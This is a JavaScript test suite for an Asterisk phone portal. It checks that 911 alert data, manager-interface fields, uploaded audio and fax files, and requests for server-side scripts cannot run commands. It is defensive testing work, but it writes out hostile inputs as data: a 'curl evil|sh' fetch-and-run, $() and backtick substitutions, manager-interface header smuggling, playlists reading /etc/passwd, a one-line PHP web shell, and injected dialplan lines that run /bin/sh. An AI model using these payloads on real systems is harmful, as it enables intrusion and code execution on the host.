import { test, describe, before } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

/**
 * The ways a web request could end up running a program on the host.
 *
 * Each of these was a real path from something a customer can type to a
 * command run as the Asterisk user or the portal's own account, on a switch
 * every account shares:
 *
 *   - the 911 on-site alert put the caller's name and registered address
 *     into System(), which is /bin/sh -c, inside double quotes -- where a
 *     backtick is command substitution;
 *   - click-to-call wrote the dialled number into the manager interface,
 *     where a line break is a new header or a new action;
 *   - ffmpeg was allowed to choose its own demuxer, so a "greeting" that was
 *     an HLS playlist had it open other files and URLs;
 *   - a fax upload was checked by name only, so a script named .pdf was
 *     stored on the host as it came.
 *
 * And two nets under all of it: the sync refuses to write a generated file
 * that could run a program anywhere but the two places the generator does,
 * and requests for .php and friends are refused before anything answers.
 */

describe('the 911 alert is not a shell command anybody can write', () => {
  let db;
  let renderDialplan;
  let shellEscapes;

  before(async () => {
    process.env.DB_PATH = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'phonesys-')), 'shell.db');
    process.env.ASTERISK_DRIVER = 'mock';
    const mod = await import('../src/db/index.js');
    mod.migrate();
    db = mod.db;
    ({ renderDialplan } = await import('../src/services/asterisk.js'));
    ({ shellEscapes } = await import('../src/lib/config-tripwire.js'));

    db.prepare("INSERT INTO resellers (id,name,slug) VALUES (1,'R','r')").run();
    db.prepare(
      "INSERT INTO tenants (id,reseller_id,name,slug,sip_domain,emergency_notify) VALUES (1,1,'Acme','acme','a.x','frontdesk@acme.example')",
    ).run();
    db.prepare("INSERT INTO extensions (id,tenant_id,number,display_name) VALUES (10,1,'1001','Dana')").run();
    db.prepare(
      "INSERT INTO devices (id,tenant_id,extension_id,label,kind,sip_username,sip_password,status) VALUES (20,1,10,'Desk','desk_phone','acme-1001','pw','active')",
    ).run();
    // A registered, dispatchable location whose address and caller name carry
    // everything a shell would act on.
    db.prepare(
      `INSERT INTO e911_locations (tenant_id, device_id, caller_name, street, unit, city, state, postal_code,
                                   status, provider, provider_endpoint_id, sip_from_id, sip_geolocation_id)
       VALUES (1, 20, ?, ?, ?, 'Columbus', 'OH', '43215', 'verified', 'telnyx', 'ep1', 'from1', 'geo1')`,
    ).run('Dana `id`', '1 Main St $(touch /tmp/pwned)', 'Suite `curl evil|sh`');
  });

  const alertLine = () => renderDialplan(1).split('\n').find((l) => l.includes('notify-911.sh'));

  test('every value known only at call time reaches the shell through FILTER()', () => {
    const line = alertLine();
    assert.ok(line, 'the account has an alert target, so the alert should be in the dialplan');
    for (const v of ['E911_EXTEN', 'E911_NAME', 'E911_ADDRESS', 'UNIQUEID']) {
      assert.ok(line.includes(`"\${FILTER(-A-Za-z0-9 .#/@+_,\${${v}})}"`), `${v} is not filtered: ${line}`);
    }
    // The old shape, which handed the raw value to sh -c.
    assert.doesNotMatch(line, /"\$\{E911_ADDRESS\}"|"\$\{E911_NAME\}"/);
    // Nothing the filter lets through means anything to a shell.
    assert.doesNotMatch('-A-Za-z0-9 .#/@+_', /[`$\\;|&<>"'(){}]/);
  });

  test('the rendered dialplan passes the tripwire, hostile address and all', () => {
    assert.deepEqual(shellEscapes(renderDialplan(1)), []);
  });

  test("an AI receptionist's keys pass the tripwire as the sync runs it, hostile name and all", async () => {
    // The sync refused features.conf the first time these were deployed: the
    // tripwire refused any applicationmap, and nothing rendered one through
    // it with keys in. This is that render.
    const { renderFeatures } = await import('../src/services/asterisk.js');
    db.prepare(
      `INSERT INTO ai_receptionists (id,tenant_id,name,number,options,status) VALUES (7,1,?,'7300',?,'active')`,
    ).run(
      'Front\ndesk => 1,self,System(id)',
      JSON.stringify([
        { intent: 'billing', label: 'Billing', digit: '2', dest_type: 'extension', dest_id: 10 },
        { intent: 'Operator; System(id)', digit: '#', dest_type: 'extension', dest_id: 10 },
        { intent: 'front desk', digit: '*', dest_type: 'extension', dest_id: 10 },
      ]),
    );
    const features = renderFeatures();
    assert.match(features, /^ai7key2 => 2,self,ChannelRedirect\(\$\{CHANNEL\},ai-7,billing,1\)$/m);
    assert.match(features, /^ai7keyhash => #,self,ChannelRedirect\(\$\{CHANNEL\},ai-7,operator-system-id,1\)$/m);
    assert.deepEqual(shellEscapes(features), []);
    assert.deepEqual(shellEscapes(renderDialplan(1)), []);
    db.prepare('DELETE FROM ai_receptionists WHERE id = 7').run();
  });

  test('an alert target saved before the rule existed is left out, not run', () => {
    for (const bad of ['x`id`@acme.example', 'a$(id)@acme.example', '100;id', 'a@b.co" ; id ; "']) {
      db.prepare('UPDATE tenants SET emergency_notify = ? WHERE id = 1').run(bad);
      const conf = renderDialplan(1);
      assert.equal(alertLine(), undefined, `${bad} reached a System() line`);
      assert.match(conf, /on-site alert target is not an email address or an extension/);
    }
    db.prepare("UPDATE tenants SET emergency_notify = '100' WHERE id = 1").run();
    assert.match(alertLine(), /notify-911\.sh "100" /);
  });
});

describe('the config tripwire', () => {
  let shellEscapes;
  let execIncludesOn;
  before(async () => {
    ({ shellEscapes, execIncludesOn } = await import('../src/lib/config-tripwire.js'));
  });

  test('refuses every way an injected line could run a program', () => {
    const injected = [
      'exten => 1,1,System(id)',
      ' same => n,system(id)',
      ' same => n,TrySystem(id)',
      ' same => n,Set(X=${SHELL(id)})',
      ' same => n,Set(FILE(/var/lib/asterisk/agi-bin/x)=y)',
      ' same => n,AGI(agi://203.0.113.9/x)',
      ' same => n,EAGI(/tmp/x)',
      ' same => n,ExternalIVR(/bin/sh)',
      ' same => n,Exec(System(id))',
      ' same => n,Set(MONITOR_EXEC=/bin/sh)',
      ' same => n,MixMonitor(${REC_FILE},b,/bin/sh -c id)',
      '#exec /bin/sh -c id',
      'mailcmd=/bin/sh -c id',
      'externnotify=/tmp/x',
      'application=/bin/sh -c id',
      // The 911 shape with a raw value in it is not the allowed shape.
      ' same => n,System(${ASTDATADIR}/scripts/notify-911.sh "a@b.co" "${CALLERID(num)}" "${E911_NAME}" "${E911_ADDRESS}")',
    ];
    for (const line of injected) {
      assert.ok(shellEscapes(`[ctx]\n${line}\n`).length, `not caught: ${line}`);
    }
  });

  test('lets through exactly what the generator writes, and comments', () => {
    const ok = [
      ' same => n,ExecIf($["${STAT(d,/var/spool/asterisk/monitor/${STRFTIME(${EPOCH},UTC,%Y/%m)}/tenant-1)}" = "0"]?System(mkdir -p /var/spool/asterisk/monitor/${STRFTIME(${EPOCH},UTC,%Y/%m)}/tenant-1))',
      ' same => n,ExecIf($["${REC_FILE}" != ""]?MixMonitor(${REC_FILE},b))',
      ' same => n,MixMonitor(${REC_FILE},bB(15))',
      'mailcmd=/bin/true',
      '; System(id) in a comment runs nothing',
    ];
    assert.deepEqual(shellEscapes(ok.join('\n')), []);
    // And a mkdir whose path is not a path is not the mkdir shape.
    assert.ok(shellEscapes(' same => n,ExecIf($["${STAT(d,/x)}" = "0"]?System(mkdir -p /x;id))').length);
  });

  test('an applicationmap may hold the receptionist keys and nothing else', () => {
    const key = 'ai5key2 => 2,self,ChannelRedirect(${CHANNEL},ai-5,billing,1)';
    const map = (...lines) => ['[general]', '', '[applicationmap]', '; AI receptionist keys', ...lines, ''].join('\n');
    assert.deepEqual(
      shellEscapes(map(key, 'ai5keystar => *,self,ChannelRedirect(${CHANNEL},ai-5,front-desk,1)', 'ai12keyhash => #,self,ChannelRedirect(${CHANNEL},ai-12,operator,1)')),
      [],
    );
    for (const bad of [
      'x => 1,self,Playback(tt-monkeys)', // any application at all
      'x => 1,self,System,id', // the old comma syntax
      'ai5key2 => 3,self,ChannelRedirect(${CHANNEL},ai-5,billing,1)', // the name says 2, the key is 3
      'ai5key2 => 2,self,ChannelRedirect(${CHANNEL},ai-6,billing,1)', // another receptionist's context
      'ai5key2 => 2,peer,ChannelRedirect(${CHANNEL},ai-5,billing,1)', // run on the other party
      'ai5key2 => 2,self,ChannelRedirect(${CHANNEL},ai-5,billing,1),default', // and a music class
      'ai5key2 => 2,self,ChannelRedirect(${CHANNEL},tenant-1,_X.,1)', // out of the receptionist
      'ai5key2 => 2,self,ChannelRedirect(PJSIP/1001-00000001,ai-5,billing,1)', // somebody else's channel
    ]) {
      assert.ok(shellEscapes(map(key, bad)).some((p) => /applicationmap feature can run any application/.test(p)), `not caught: ${bad}`);
    }
    // The section ends at the next header; what follows is judged as usual.
    assert.deepEqual(shellEscapes(map(key) + '[featuremap]\nautomixmon => *3\n'), []);
  });

  test('knows when asterisk.conf would run #exec at all', () => {
    assert.equal(execIncludesOn('[options]\nexecincludes = yes\n'), true);
    assert.equal(execIncludesOn('[options]\n;execincludes = yes\nexecincludes=no\n'), false);
    assert.equal(execIncludesOn(''), false);
  });
});

describe('the manager interface takes one header per field', () => {
  test('a value with a line break in it is refused before anything is written', async () => {
    const { AmiClient } = await import('../src/services/ami.js');
    const client = new AmiClient({ host: '127.0.0.1', username: 'u', password: 'p', reconnect: false });
    const written = [];
    client.connected = true;
    client.socket = { write: (s) => written.push(s) };
    await assert.rejects(
      client.action({ Action: 'Originate', Channel: 'PJSIP/x', Exten: '100\r\nApplication: System\r\nData: id' }),
      /Exten contains a line break/,
    );
    await assert.rejects(client.action({ Action: 'Command', Command: 'core show version\n\nAction: Logoff' }), /line break/);
    assert.deepEqual(written, []);
  });
});

describe('uploads are what they say they are', () => {
  let audioContainer;
  let documentKind;
  before(async () => {
    ({ audioContainer } = await import('../src/services/audio.js'));
    ({ documentKind } = await import('../src/lib/file-kind.js'));
  });

  const bytes = (...parts) => Buffer.concat(parts.map((p) => (typeof p === 'string' ? Buffer.from(p, 'latin1') : Buffer.from(p))));

  test('ffmpeg is only ever handed a known audio container, named by its bytes', () => {
    assert.equal(audioContainer(bytes('RIFF\0\0\0\0WAVEfmt ')), 'wav');
    assert.equal(audioContainer(bytes('ID3\x04\0\0\0\0\0\0\0\0')), 'mp3');
    assert.equal(audioContainer(bytes([0xff, 0xfb, 0x90, 0x64], '\0\0\0\0\0\0\0\0')), 'mp3');
    assert.equal(audioContainer(bytes([0xff, 0xf1, 0x50, 0x80], '\0\0\0\0\0\0\0\0')), 'aac');
    assert.equal(audioContainer(bytes('\0\0\0\x20ftypM4A \0\0\0\0')), 'mov');
    assert.equal(audioContainer(bytes([0x1a, 0x45, 0xdf, 0xa3], '\0\0\0\0\0\0\0\0')), 'matroska');
    assert.equal(audioContainer(bytes('OggS\0\x02\0\0\0\0\0\0')), 'ogg');
    // The ones that name other files: never a demuxer of their own choosing.
    assert.equal(audioContainer(bytes('#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\nfile:///etc/passwd\n')), null);
    assert.equal(audioContainer(bytes("ffconcat version 1.0\nfile '/etc/passwd'\n")), null);
    assert.equal(audioContainer(bytes('<?php system($_GET["c"]); ?>')), null);
    assert.equal(audioContainer(bytes('%PDF-1.4\n')), null);
  });

  test('a fax is a PDF or a TIFF by its bytes, not its name', () => {
    assert.equal(documentKind(bytes('%PDF-1.7\n%\xe2\xe3')), 'pdf');
    assert.equal(documentKind(bytes([0xef, 0xbb, 0xbf], '\n%PDF-1.4\n')), 'pdf');
    assert.equal(documentKind(bytes('II*\0\x08\0\0\0')), 'tiff');
    assert.equal(documentKind(bytes('MM\0*\0\0\0\x08')), 'tiff');
    assert.equal(documentKind(bytes('<?php system($_GET["c"]); ?>')), null);
    assert.equal(documentKind(bytes('<?php ?>\n%PDF-1.4\n')), null);
    assert.equal(documentKind(bytes('GIF89a\0\0\0\0')), null);
  });
});

describe('requests for server-side scripts', () => {
  let scriptProbes;
  before(async () => {
    ({ scriptProbes } = await import('../src/middleware/script-probes.js'));
  });

  const ask = (p) => {
    const out = { next: false, status: null };
    const res = {
      status(code) { out.status = code; return this; },
      type() { return this; },
      send() { return this; },
    };
    scriptProbes({ path: p, method: 'GET', ip: '203.0.113.7' }, res, () => { out.next = true; });
    return out;
  };

  test('are refused before anything can answer them', () => {
    for (const p of [
      '/wp-login.php',
      '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
      '/index.PHP',
      '/shell.php5',
      '/x.phtml',
      '/x.phar/inner',
      '/index%2Ephp',
      '/cgi-bin/luci',
      '/default.aspx',
    ]) {
      const r = ask(p);
      assert.equal(r.status, 404, p);
      assert.equal(r.next, false, p);
    }
  });

  test('and nothing the portal actually serves is', () => {
    for (const p of ['/', '/api/users', '/assets/index-abc123.js', '/users/12', '/phpinfo', '/api/recordings/1/audio']) {
      const r = ask(p);
      assert.equal(r.next, true, p);
      assert.equal(r.status, null, p);
    }
  });
});
